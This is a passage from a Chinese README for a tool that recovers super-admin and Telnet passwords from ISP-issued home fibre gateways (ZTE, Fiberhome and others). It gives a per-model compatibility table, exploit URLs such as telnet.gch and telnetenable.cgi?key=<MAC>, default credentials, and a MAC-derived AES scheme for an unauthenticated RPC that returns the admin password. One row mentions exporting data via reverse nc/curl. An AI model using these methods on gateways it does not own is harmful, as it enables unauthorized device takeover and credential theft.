- [@meetinnet](https://github.com/meetinnet) —— issue #3：`[Mini web server]` 案例，确认了非 `.gch` 固件的边界。
- [@Cube-sugar258](https://github.com/Cube-sugar258) —— issue #3：SK-D740L 的 23 端口未开放案例。

如果上面的名单漏了你，或者你的报告还没被修复——欢迎继续开 issue，
附上脚本打印的 `指纹 Server=... title=... 特征=...` 那一行，定位会快很多。

## 机型兼容性

> **UNG220Z、HG6201T、HG5585F-C 经过真机验证。** 其余型号来自社区公开案例或 issue 日志，
> 标注 📄 表示「有别人的成功记录，但我没有复现」。

| 型号 | 状态 | 关键方法 | 来源 |
|---|---|---|---|
| UNG220Z | ✅ 真机验证 | `telnet.gch` → 越权读账号 → `sidbg` 解密 | 本项目实测 |
| HN8141N | ⚠️ 部分（仅登录） | 华为 e8-c，原生界面在 **8080**（80 是电信 LuCI 门户）；普通账号可登录，未找到开 Telnet 入口 | [issue #64](https://github.com/Hut-hzf/ung220z-tool/issues/64) |
| HG6142A-C | ⚠️ 部分（只读） | 烽火联通 `/cgi-bin/ajax` 后端：`sha256` 登录后可读超管账号名与 WAN 表；未找到超管口令接口 | [issue #46](https://github.com/Hut-hzf/ung220z-tool/issues/46) |
| 烽火 HG5585F-C | ✅ 真机验证 | 烽火 Pro 平台：`/fh_tool/api` 未认证 RPC，MAC 派生 AES-128-CBC → `GetAdminAccount` 读超管口令；probe 用 `/fh_api` 的 `get_refresh_sessionid` | 本项目实测 / `models/hg5585f_c.py` |
| 中国联通智能网关（烽火 Pro 平台） | ✅ 真机验证 | 同 Pro 平台：probe 靠 `/fh_api/tmp/FHNCAPIS?ajaxmethod=get_refresh_sessionid` 判定；`/cgi-bin/ajax`、`/webFac` 均 403，8080 未监听；`-m` 给背签 MAC → `GetAdminAccount` 读出超管口令 `CUAdmin`；`--enable-telnet` 开关 23 并自动恢复 | 本项目实测（上海联通 CH_CU/SH，V03.00.M0000 / WKE2.094.906）/ `models/fh_pro.py` |
| UNG300Z | 📄 社区实测 | 九联/四川移动：与 UNG220Z 同流程，`telnet.gch` → Web 读 `DevAuthInfo` | [issue #62](https://github.com/Hut-hzf/ung220z-tool/issues/62) |
| TEWA-7100A | ⚠️ 需浏览器 token | 天邑/移动 HGS：`/getObjs` 读 Telnet 凭据 → 开 Telnet → `grep lastgood.xml` 取 `aucTeleAccount*`；**登录接口未公开** | [issue #51](https://github.com/Hut-hzf/ung220z-tool/issues/51) |
| TEWA-768G | ⚠️ 待真机验证 | 天邑/电信 SCTY 博通：`entelnet.cgi` → Telnet `telnetadmin` → MAC 派生 `su` → `/data/psi`（反向 nc/curl 导出 + MD5）→ LZW → 取 `X_CT-COM_TeleComAccount/Password` → 8080 超管页验证；`ontkit scty` / `models/tewa768g.py` | 恩山实测帖 + 附带 C# 工具 v1/v3 源码（本分支实现） |
| H5-9 | 📄 社区实测 | 吉比特/中兴，广东移动 V32.AA1.04：主流程直接跑通；8080 无 webFac，别用工厂模式 | [issue #48](https://github.com/Hut-hzf/ung220z-tool/issues/48) |
| UNG953h1-S | 📄 公开案例 | Telnet 默认 `useradmin/useradmin`；配置解密用 `lastgood.xml` | [cnblogs](https://www.cnblogs.com/Prego/p/22631311) |
| HG6042A1 | 📄 公开案例 | **烽火**：`/cgi-bin/telnetenable.cgi?telnetenable=1&key=<MAC>`，登录 `admin/Fh@<MAC后6位>`，`load_cli factory` → `show admin_pwd` | [阿凡博客](https://blog.iafan.com/post-6.html) |
| GM232 | 📄 公开案例 | `telnet.gch` **必须把 `%` 编码成 `%25`**；Telnet 口令在 `config.bin` 备份里（RouterPassView 搜 `TS_UPwd`） | [萝卜头论坛](https://bbs.luobotou.org/forum.php?mod=viewthread&tid=49623) |
| UNP720Z | ⚠️ 未验证 | 仅知 `telnet.gch` 成功但 Telnet 账号不同 | issue 反馈 |
| ZXHN F7615UV3b | ⚠️ 未验证 | 中兴，联通定制 | `models/f7615uv3b.py` |
| ZXHN F673AV9a | ⚠️ 未验证 | 中兴，移动定制 | `models/f673av9a.py` |
| ZXHN F650 | ⚠️ 未验证 | 中兴，天翼网关（80 LuCI / 8080 原生） | `models/f650.py` |
| ZXHN G7611V2 | ⚠️ 未验证 | 中兴 FTTR | `models/g7611v2.py` |
| GS3202 | ⚠️ 未验证 | 中兴 + 吉比特（移动） | `models/gs3202.py` |
| 烽火 HG6543C1 | 📄 公开案例 | 烽火，`telnetenable.cgi?key=<MAC>` | `models/hg6543c1.py` |
| 烽火 HG6145D1 | ✅ 真机验证 | 烽火，`telnetenable.cgi`（**80 端口**，key 用 **br0 = 标签 MAC +1**）→ `admin/Fh@<后6位>` → `show admin_pwd` | `models/hg6145d1.py` |
| 烽火 HG6201T | ✅ 真机验证 | `imagefileupdate.cgi` U 盘备份 → FTP 下载 → 解 tar/Base64 取超管与 Telnet 口令 | `models/hg6201t.py` |
| 九联 UNG953H-S | 📄 公开案例 | HSAN webcmcc，DH 会话密钥 | `models/ung953h_s.py` |
| 创维 DT741-csf | ❌ 未知 | 家族未确认，先 probe | `models/dt741_csf.py` |
| 联通 SG631V | ❌ 未知 | 无公开资料，先 probe | `models/sg631v.py` |
| SK-D740L | ❌ 无资料 | 仅知 23 端口未开 | issue 反馈 |

### 关于 `%` 的坑（重要）

早期版本直接把口令拼进 URL，`aDm8H%MdA` 会被当成非法百分号转义，服务器返回 **400 Bad Request**。
v1.2 起检测到 `% & # ? + 空格` 时优先发送编码版：

```
http://192.168.1.1/usr=CMCCAdmin&psw=aDm8H%25MdA&cmd=1&telnet.gch
```

### 烽火机型

```bash
python3 -m ontkit fiberhome -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
# 或按型号
python3 models/hg6042a1.py -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
python3 models/hg6145d1.py -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
```

流程：用 MAC 开 Telnet → `admin/Fh@<MAC后6位>` 登录 → `load_cli factory` → `show admin_pwd`。

`enable_telnet()` 会把 **80 与 8080** 都试一遍，并把 **标签 MAC / +1 / -1** 三个候选都试一遍，
命中即停，最后打印实际生效的 `port` 与 `key`：

```
[..] HTTP   :80   /cgi-bin/telnetenable.cgi?telnetenable=1&key=AAAA...00 → 200 未开启
[..] HTTP   :8080 /cgi-bin/telnetenable.cgi?telnetenable=1&key=AAAA...00 → 200 未开启
[..] HTTP   :80   /cgi-bin/telnetenable.cgi?telnetenable=1&key=AAAA...01 → 200 开启成功
[..] DATA   Telnet 已开启  port=80  key=AAAA...01
```

判定成功**只看页面里的 `if( '1' == '1' )`**，HTTP 200 不代表成功——失败同样回 200，这点很容易被坑。

### 烽火 HG6145D1（移动定制）踩坑记录

| 现象 | 原因 |
|---|---|
| `telnetenable.cgi` 在 8080 上 404 | HG6145D1 的 thttpd 在 **80**；8080 是 Jetty 的另一个 JSON 服务 |
| 用标签 MAC 开 Telnet 回 `'0'` | key 要的是 **br0（LAN 口）MAC**，通常是标签 MAC 的 **+1**；`show all` 里 `onu_mac` 与 `br0_mac` 差 1 |
| `ontkit probe` 把设备判成 `zte` | 8080 上的 Jetty 对任意路径都回 `200 no_cmd_match`，旧版据此误判成 webFac。已修：应答为 `no_cmd_match` 时不计入 `zte-factory` |
| 脚本登录 `/cgi-bin/ajax` 报 502 | 该 CGI 只吃 HTTP/1.0；HTTP/1.1 keep-alive 会 502。浏览器登录不受影响，脚本用 `curl --http1.0` 或 `Connection: close` |
| `show admin_pwd` 与 Web 登录口令是否一致 | 一致：`telecomadmin` + `show admin_pwd` 的值，可回灌 `/cgi-bin/ajax` 的 `ajaxmethod=do_login`（密码 base64）验证，返回 `login_result:0` |

### 烽火 Pro 平台（HG5585F-C，真机验证）

上海联通 V03.00.M0000、硬件 WKE2.094.906 实测；与上面 `telnetenable.cgi` 是不同后端：

```bash
python3 -m ontkit fiberhome-pro -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
```

- probe：`GET /fh_api/tmp/FHNCAPIS?ajaxmethod=get_refresh_sessionid` → `{"sessionid": "..."}`（免认证；连续快查可能返回 204/429，工具会退避重试并区分“限流”与“不是 Pro”）。
- `GET/POST /fh_api` 命中端口会随 `probe` / `detect_family` 一起传递（8080 上命中时后续命令自动带 `-p 8080`）。
- 用 MAC（12 位大写）派生 AES key/iv：`d = sha256(MAC).hexdigest()`，`key = d[2i+2]`，`iv = d[3i+3]`
- `POST /fh_tool/api`，body = `Base64(AES-128-CBC-PKCS7({"index":"1","func":"..."}))`，`Content-Type: text/plain`
- `GetDevInfo` → 型号/版本/SN；`GetAdminAccount` → `adminname` / `adminpwd`（超管口令）
- `GetTelnetInfo` → `info4` 为 su 口令（本机 info1/info2/info3 为空）；`TelnetEnable`（`telnet=1/0`）可开关 23
- 本机 80 可用、8080 未监听；`/cgi-bin/ajax`、`web_get_brmad` 均 403（不是 `/cgi-bin/ajax` 后端，MAC 也不能自动读）
- `--enable-telnet` 只在 23 未开时调 `TelnetEnable(1)`（原本已开不动）；默认读完只把本次开启的关回 `0`，不会把原本已开的 Telnet 关掉；RPC `result` 非 0 会报错，失败原因（`http_403` / `decrypt_failed` / `rpc_result_nonzero` …）与 `no_admin_password` 分开输出

MAC 现在可以自动找：设备与本机同网段时，工具会从邻居表（`ip neigh` / `arp -n` /
Windows `arp -a`、`ipconfig /arp`）读出 MAC 并在日志里打印；读不到才问你
（设备在路由后面是正常的）。另外标签 MAC 与 br0 常常差 1，解不开密钥时会自动
换 `+1` / `-1` 再试，命中哪个会在日志里说明。整条链只依赖标准库，
`cryptography` 有装只是更快一点。

### GM232 这类「Telnet 选项时有时无」的机型

社区经验：Telnet 开关只在**恢复出厂、TR-069 下发配置之前**存在。所以顺序是：

1. 恢复出厂 → 用 `CMCCAdmin / aDm8H%MdA` 登录（此时是默认超密）
2. 立刻开 Telnet（`telnet.gch` 或「管理 → 设备管理」里的选项）
3. 再去「备份配置文件」下载 `config.bin`，用 RouterPassView 搜 `TS_UPwd`

## 免责声明

本项目仅用于教育与自有设备维护。使用者应确保对目标设备拥有合法管理权限。
